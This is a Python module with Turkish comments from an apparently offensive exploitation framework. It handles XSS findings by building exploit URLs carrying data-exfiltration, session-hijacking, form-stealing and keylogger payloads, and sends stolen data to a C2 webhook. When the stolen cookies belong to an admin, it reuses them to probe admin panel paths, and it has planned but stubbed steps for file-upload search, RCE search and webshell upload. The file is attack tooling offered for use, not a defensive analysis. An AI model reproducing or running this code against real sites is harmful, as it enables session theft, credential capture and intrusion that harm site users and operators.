"""
XSS Handler - Cross-Site Scripting Exploit Handler

Bu handler XSS zafiyetlerini exploit eder ve veri exfiltration işlemlerini
yönetir. Smart chaining ile admin session çalındığında otomatik olarak
admin paneli araması yapar.
"""

import logging
import asyncio
from typing import Dict, Any, List
from config import XSS_HANDLER_CONFIG, CHAINING_RULES, C2_WEBHOOK_URL


class XSSHandler:
    """XSS exploit handler"""
    
    def __init__(self, framework):
        self.framework = framework
        self.logger = logging.getLogger(self.__class__.__name__)
        self.config = XSS_HANDLER_CONFIG
        self.exfiltrated_data = []
        
    async def handle(self, vuln: Dict[str, Any]) -> Dict[str, Any]:
        """
        XSS zafiyetini exploit et
        
        Args:
            vuln: Zafiyet bilgileri
            
        Returns:
            Exploit sonuçları
        """
        self.logger.info(f"🎭 XSS exploit başlatılıyor: {vuln['url']}")
        
        result = {
            "vulnerability": vuln,
            "success": True,  # XSS her zaman başarılı kabul edilir
            "payloads": [],
            "exfiltrated": [],
            "next_steps": []
        }
        
        try:
            # 1. Data exfiltration payload oluştur
            if self.config["auto_exfiltrate"]:
                exfil_payload = self.framework.xss_engine.generate_exfil_payload(
                    target_data=self.config["target_data"]
                )
                result["payloads"].append({
                    "type": "exfiltration",
                    "payload": exfil_payload,
                    "url": self._build_payload_url(vuln, exfil_payload)
                })
            
            # 2. Session hijacking payload
            if self.config["session_hijack"]:
                session_payload = self.framework.xss_engine.generate_session_hijack_payload()
                result["payloads"].append({
                    "type": "session_hijack",
                    "payload": session_payload,
                    "url": self._build_payload_url(vuln, session_payload)
                })
            
            # 3. Form stealer
            form_payload = self.framework.xss_engine.generate_form_stealer_payload()
            result["payloads"].append({
                "type": "form_stealer",
                "payload": form_payload,
                "url": self._build_payload_url(vuln, form_payload)
            })
            
            # 4. Keylogger (config'de aktifse)
            if self.config.get("keylogger", False):
                keylogger_payload = self.framework.xss_engine.generate_keylogger_payload()
                result["payloads"].append({
                    "type": "keylogger",
                    "payload": keylogger_payload,
                    "url": self._build_payload_url(vuln, keylogger_payload)
                })
            
            # 5. C2 listener'ı başlat (gerçek senaryoda)
            self.logger.info(f"📡 C2 endpoint: {C2_WEBHOOK_URL}")
            result["c2_endpoint"] = C2_WEBHOOK_URL
            
            # 6. Smart Chaining: XSS -> Admin Session -> RCE
            if CHAINING_RULES["xss_to_admin_session"]["enabled"]:
                result["next_steps"] = CHAINING_RULES["xss_to_admin_session"]["actions"]
                self.logger.info("🔗 Smart chaining aktif - Admin session bekleniyor...")
            
            # Payload'ları kaydet
            self._save_payloads(result["payloads"])
            
            self.logger.info(f"✅ {len(result['payloads'])} payload oluşturuldu")
            
        except Exception as e:
            self.logger.error(f"XSS exploit hatası: {e}", exc_info=True)
            result["error"] = str(e)
        
        return result
    
    def _build_payload_url(self, vuln: Dict[str, Any], payload: str) -> str:
        """Payload ile birlikte exploit URL'i oluştur"""
        import urllib.parse
        
        base_url = vuln["url"]
        param = vuln["parameter"]
        
        # Payload'u encode et
        encoded_payload = urllib.parse.quote(payload)
        
        if '?' in base_url:
            return f"{base_url}&{param}={encoded_payload}"
        else:
            return f"{base_url}?{param}={encoded_payload}"
    
    def _save_payloads(self, payloads: List[Dict[str, Any]]):
        """Payload'ları dosyaya kaydet"""
        from pathlib import Path
        import json
        from datetime import datetime
        
        payloads_dir = Path(__file__).parent.parent / "payloads"
        payloads_dir.mkdir(exist_ok=True)
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        payload_file = payloads_dir / f"xss_payloads_{timestamp}.json"
        
        with open(payload_file, "w") as f:
            json.dump(payloads, f, indent=2)
        
        self.logger.info(f"💾 Payload'lar kaydedildi: {payload_file}")
    
    async def process_exfiltrated_data(self, data: Dict[str, Any]):
        """
        C2'den gelen exfiltrated data'yı işle (webhook handler'dan çağrılır)
        
        Args:
            data: Sızdırılan veri
        """
        self.logger.info("📥 Exfiltrated data alındı")
        self.exfiltrated_data.append(data)
        
        # Framework'e bildir
        self.framework.results["exfiltrated_data"].append(data)
        
        # Admin cookie tespit edildi mi?
        if self._is_admin_session(data):
            self.logger.warning("🎯 ADMİN SESSION TESPİT EDİLDİ!")
            await self._exploit_admin_session(data)
    
    def _is_admin_session(self, data: Dict[str, Any]) -> bool:
        """Admin session olup olmadığını kontrol et"""
        
        # Cookie'lerde admin pattern ara
        cookies = data.get("cookies", "")
        
        admin_patterns = [
            "admin", "administrator", "root", "superuser",
            "role=admin", "isAdmin=true", "admin_token"
        ]
        
        return any(pattern.lower() in cookies.lower() for pattern in admin_patterns)
    
    async def _exploit_admin_session(self, session_data: Dict[str, Any]):
        """
        Admin session ile smart chaining - Admin paneli ara ve RCE dene
        """
        self.logger.info("🔗 Smart Chaining: Admin session -> RCE arama")
        
        try:
            # 1. Admin paneli ara
            admin_panel = await self._search_admin_panel(session_data)
            
            if admin_panel:
                self.logger.warning(f"🎯 Admin panel bulundu: {admin_panel}")
                
                # 2. File upload ara
                upload_points = await self._search_file_upload(admin_panel, session_data)
                
                # 3. RCE endpoint ara
                rce_endpoints = await self._search_rce_endpoints(admin_panel, session_data)
                
                # 4. Webshell yüklemeyi dene
                if upload_points:
                    await self._attempt_shell_upload(upload_points[0], session_data)
        
        except Exception as e:
            self.logger.error(f"Admin session exploit hatası: {e}")
    
    async def _search_admin_panel(self, session_data: Dict[str, Any]) -> str:
        """Admin paneli ara"""
        import aiohttp
        
        base_url = session_data.get("url", "").rsplit('/', 1)[0]
        admin_paths = [
            "/admin", "/administrator", "/wp-admin", "/admin.php",
            "/dashboard", "/cpanel", "/control", "/manage"
        ]
        
        # Session cookie'lerini kullan
        cookies = self._parse_cookies(session_data.get("cookies", ""))
        
        async with aiohttp.ClientSession(cookies=cookies) as session:
            for path in admin_paths:
                try:
                    test_url = f"{base_url}{path}"
                    async with session.get(test_url, timeout=5, ssl=False) as response:
                        if response.status == 200:
                            content = await response.text()
                            # Admin panel pattern'leri ara
                            if any(p in content.lower() for p in ["admin", "dashboard", "control panel"]):
                                return test_url
                except:
                    continue
        
        return None
    
    async def _search_file_upload(self, admin_url: str, session_data: Dict[str, Any]) -> List[str]:
        """File upload endpoint'leri ara"""
        # Demo implementasyonu
        self.logger.info("🔍 File upload araştırılıyor...")
        return []
    
    async def _search_rce_endpoints(self, admin_url: str, session_data: Dict[str, Any]) -> List[str]:
        """RCE endpoint'leri ara"""
        # Demo implementasyonu
        self.logger.info("🔍 RCE endpoint'leri araştırılıyor...")
        return []
    
    async def _attempt_shell_upload(self, upload_url: str, session_data: Dict[str, Any]):
        """Webshell yüklemeyi dene"""
        self.logger.info("🐚 Webshell yükleme denemesi...")
        # Demo implementasyonu
        pass
    
    def _parse_cookies(self, cookie_string: str) -> dict:
        """Cookie string'ini dict'e çevir"""
        cookies = {}
        if cookie_string:
            for item in cookie_string.split(';'):
                if '=' in item:
                    key, value = item.strip().split('=', 1)
                    cookies[key] = value
        return cookies
